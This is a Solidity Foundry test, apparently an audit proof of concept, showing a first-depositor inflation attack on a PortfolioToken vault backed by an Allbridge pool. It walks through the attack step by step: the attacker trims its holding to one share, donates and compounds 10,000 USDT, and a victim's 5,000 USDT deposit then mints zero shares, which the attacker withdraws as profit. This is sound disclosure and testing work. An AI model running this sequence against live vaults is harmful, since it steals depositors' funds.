// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Pool} from "allbridge-core-evm-contracts/contracts/Pool.sol";
import {PortfolioToken} from "../../contracts/PortfolioToken.sol";
import {IPool} from "../../contracts/interfaces/IPool.sol";

contract USDT6 is ERC20 {
    constructor() ERC20("Tether USD", "USDT") {}
    function decimals() public pure override returns (uint8) { return 6; }
    function mint(address to, uint a) external { _mint(to, a); }
}

contract MTH_H1_Test is Test {
    USDT6 usdt;
    Pool pool;
    PortfolioToken pt;
    address lp = makeAddr("existingPoolLP");
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        usdt = new USDT6();
        // Real Allbridge Pool: router (unused here), A=20, feeShare 0.15%, balanceRatioMin 5%
        pool = new Pool(address(0xBEEF), 20, ERC20(address(usdt)), 15, 500, "LP USDT", "LP-USDT");
        pt = new PortfolioToken("Core Yield", "CYD");
        // owner wires the pool exactly like ignition/modules: setPool(i, pool)
        pt.setPool(0, IPool(address(pool)));

        // Pre-existing pool liquidity from unrelated LP (realistic live pool)
        usdt.mint(lp, 1_000_000e6);
        vm.startPrank(lp);
        usdt.approve(address(pool), type(uint).max);
        pool.deposit(1_000_000e6);
        vm.stopPrank();

        usdt.mint(attacker, 10_010e6);
        usdt.mint(victim, 5_000e6);
    }

    function test_MTH_H1_firstDepositorInflationStealsDeposit() public {
        uint attackerStart = usdt.balanceOf(attacker);

        // 1. Attacker becomes first depositor, then withdraws down to 1 real share
        vm.startPrank(attacker);
        usdt.approve(address(pt), type(uint).max);
        pt.deposit(10e6, 0);
        uint realAfterDeposit = pt.subBalanceOf(attacker, 0); // == real when R==T
        console.log("attacker initial LP/real shares:", realAfterDeposit);
        pt.subWithdraw(realAfterDeposit - 1, 0);
        vm.stopPrank();

        // read real total supply via MultiToken storage-independent path:
        // with R==T, virtual==real; assert exactly 1 LP backing
        assertEq(pool.balanceOf(address(pt)), 1, "1 LP left");
        console.log("virtual total after trim:", pool.balanceOf(address(pt)));

        // 2. Donate USDT directly to PortfolioToken and compound it
        vm.prank(attacker);
        usdt.transfer(address(pt), 10_000e6);
        pt.subDepositRewards(0);
        console.log("virtual total after donation:", pool.balanceOf(address(pt)));
        console.log("attacker virtual balance:", pt.subBalanceOf(attacker, 0));

        // 3. Victim deposits 5,000 USDT
        vm.startPrank(victim);
        usdt.approve(address(pt), type(uint).max);
        pt.deposit(5_000e6, 0);
        vm.stopPrank();
        uint victimBal = pt.balanceOf(victim);
        uint victimSub = pt.subBalanceOf(victim, 0);
        console.log("victim deposit (USDT 6dp):", uint(5_000e6));
        console.log("victim virtual balance after deposit:", victimSub);
        console.log("virtual total after victim:", pool.balanceOf(address(pt)));
        assertEq(victimBal, 0, "victim got zero shares");
        assertEq(victimSub, 0, "victim got zero sub shares");

        // 4. Attacker withdraws everything
        vm.startPrank(attacker);
        pt.subWithdraw(pt.subBalanceOf(attacker, 0), 0);
        vm.stopPrank();
        uint attackerEnd = usdt.balanceOf(attacker);
        console.log("attacker start USDT:", attackerStart);
        console.log("attacker end USDT:", attackerEnd);
        console.log("attacker profit USDT:", attackerEnd - attackerStart);

        // Victim cannot withdraw anything
        uint victimBefore = usdt.balanceOf(victim);
        vm.prank(victim);
        pt.withdraw(5_000_000);
        vm.prank(victim);
        pt.subWithdraw(0, 0);
        assertEq(usdt.balanceOf(victim), victimBefore, "victim withdraws nothing");
        assertEq(victimBefore, 0, "victim lost entire deposit");
        console.log("victim USDT after attempts:", usdt.balanceOf(victim));

        assertGt(attackerEnd, attackerStart, "attacker profits");
        assertApproxEqAbs(attackerEnd - attackerStart, 5_000e6, 10e6, "profit ~ victim deposit");
    }
}
